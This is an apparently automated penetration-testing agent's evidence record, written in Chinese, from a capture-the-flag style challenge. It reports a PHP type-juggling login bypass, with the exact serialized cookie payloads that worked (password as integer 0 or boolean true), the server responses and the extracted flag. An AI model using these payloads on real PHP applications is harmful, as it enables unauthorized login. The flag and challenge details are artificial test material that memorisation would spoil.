# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"output_evidence","evidence":"## PHP 类型混淆绕过登录获取 Flag\n\n**主体**: GET /index.php Cookie creds (PHP 序列化类型混淆)\n**动作**: 构造 password 字段为非字符串类型的 PHP 序列化数组并 Base64 编码作为 creds Cookie 发送 GET 请求\n**观测**:\n- `password_as_int_0` (`a:2:{s:8:\"username\";s:5:\"admin\";s:8:\"password\";i:0;}`) → HTTP 200, Content-Length 3248, 响应体包含 `flag{f42b6ccb-617d-4aad-b3ea-f96f1d1c85a3}`\n- `password_as_bool_true` (`a:2:{s:8:\"username\";s:5:\"admin\";s:8:\"password\";b:1;}`) → HTTP 200, Content-Length 3248, 同样返回 flag\n- `password_as_array` 与 `password_as_null` 未触发 flag（Content-Length 3188）\n**控制含义**: 服务端使用松散比较 (`==`) 校验 password 字段，当 password 为整数 0 或布尔 true 时绕过字符串比对逻辑；确认漏洞为 PHP Type Juggling，Flag 已成功提取。","identifier":"cookie_type_juggling_flag_found","next_movements":[{"id":"test_auth_bypass","op":"done"},{"id":"extract_flag","op":"done"}]}
```

